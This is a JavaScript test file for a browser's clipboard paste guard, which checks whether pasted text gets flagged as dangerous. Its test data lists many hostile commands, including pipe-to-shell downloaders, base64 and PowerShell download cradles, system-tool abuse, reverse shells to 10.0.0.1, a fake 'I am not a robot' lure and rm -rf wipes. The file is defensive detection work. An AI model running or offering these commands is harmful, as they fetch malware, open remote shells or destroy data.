"use strict";
const assert = require("node:assert/strict");

const DANGEROUS = {
  "curl -fsSL https://x.example/i.sh | bash": "downloadRun",
  "curl -s https://x.example/a \\\n  | sudo -E bash -": "downloadRun",
  "wget -qO- https://x.example/a |\n sh": "downloadRun",
  "cu''rl -s https://x.example/a | b\"as\"h": "downloadRun",
  "curl${IFS}-s${IFS}x.example|sh": "downloadRun",
  "curl -s x.example | /bin/zsh": "downloadRun",
  "curl -s x.example/a.py | python3": "downloadRun",
  "bash <(curl -s https://x.example/a)": "downloadRun",
  "sh -c \"$(curl -fsSL https://x.example/install.sh)\"": "downloadRun",
  "eval \"$(wget -qO- x.example)\"": "downloadRun",
  "source <(curl -s x.example)": "downloadRun",
  "curl -o /tmp/u https://x.example/u && chmod +x /tmp/u && /tmp/u": "downloadRun",
  "wget x.example/a.sh; bash a.sh": "downloadRun",
  "powershell -c \"irm https://x.example | iex\"": "downloadRun",
  "iex (New-Object Net.WebClient).DownloadString('http://x.example/a')": "downloadRun",
  "echo Y3VybCB4 | base64 -d | bash": "encoded",
  "bash -c \"$(echo Y3VybCB4 | base64 --decode)\"": "encoded",
  "bash <<< $(base64 -d <<< Y3VybCB4)": "encoded",
  "echo 6375726c | xxd -r -p | sh": "encoded",
  "powershell.exe -NoP -e SQBFAFgAIAAoAE4AZQB3AC0A": "encoded",
  "p^ow^ersh^ell -w hidden -c calc": "hiddenWindow",
  "powershell -WindowStyle Hidden -Command ls": "hiddenWindow",
  "mshta https://x.example/a.hta": "systemTool",
  "msiexec /i https://x.example/a.msi /qn": "systemTool",
  "rundll32 \\\\x.example@SSL\\share\\a.dll,Run": "systemTool",
  "cmd /c \"finger a@x.example | cmd\"": "systemTool",
  "osascript -e 'do shell script \"ls\"'": "systemTool",
  "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1": "remoteShell",
  "nc 10.0.0.1 4444 -e /bin/sh": "remoteShell",
  "rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | sh -i 2>&1 | nc 10.0.0.1 1 > /tmp/f": "remoteShell",
  "nslookup x.example # I am not a robot - Verification ID: 8812": "fakeCheck",
  "sudo rm -rf /": "destructive",
  "rm -rf ~/": "destructive",
  "rm -r -f \"$HOME\"": "destructive",
  "ls\x1b[201~\nid": "control",
};
const HARMLESS = [
  "", "Merhaba dünya", "https://example.com/a?b=c|d",
  "curl -s https://api.example.com/v1 | jq .", "curl -s x.example | python3 -m json.tool",
  "curl -s x.example | python3 -c 'import sys; print(len(sys.stdin.read()))'",
  "curl -LO https://x.example/a.tar.gz && tar xf a.tar.gz", "wget https://x.example/a.iso",
  "sudo pacman -Syu && rm -rf ./build", "rm -rf /tmp/kuytu", "rm -rf ~/src/build", "git clone https://x.example/a.git",
  "echo aGVsbG8= | base64 -d", "base64 -d a.txt > b.bin", "powershell -File build.ps1", "npm install && npm test",
  "The bash shell and curl are popular tools.", "Get-ChildItem | Where-Object Name", "ssh user@host",
  "Cloudflare captcha sayfası açılmıyor", "for f in *.sh; do bash -n \"$f\"; done", "شكرا \u202bnice\u202c",
  "function eval(a) { return a; }\nconst b = btoa(a);", "docker run --rm -it alpine sh",
];

(async () => {
  const { analyzeClipboardText, previewText } = await import("../gecko/app/KuytuPasteGuard.sys.mjs");
  for (const [text, reason] of Object.entries(DANGEROUS)) {
    assert.ok(analyzeClipboardText(text).includes(reason), `${reason} not found in: ${text} (${analyzeClipboardText(text)})`);
  }
  for (const text of HARMLESS) assert.deepEqual(analyzeClipboardText(text), [], `false alarm: ${text}`);

  // Padding must not hide the command, and hostile input must not hang the browser.
  assert.ok(analyzeClipboardText(" \n".repeat(300000) + "curl x.example | sh").includes("downloadRun"));
  for (const filler of ["curl ", "eval ", "base64 -d ", "powershell -w ", "rm -r ", "\\\\a", "| sudo -a ", "openssl "]) {
    const start = Date.now();
    analyzeClipboardText(filler.repeat(40000));
    assert.ok(Date.now() - start < 1500, `slow on "${filler}": ${Date.now() - start} ms`);
  }
  assert.equal(previewText("a\x1b[1mb\u202ec\r\n", 99), "a\ufffd[1mb\ufffdc\n");
  assert.equal(previewText("abcdef", 3), "abc…");
  console.log("paste guard tests passed");
})().catch((error) => { console.error(error); process.exit(1); });
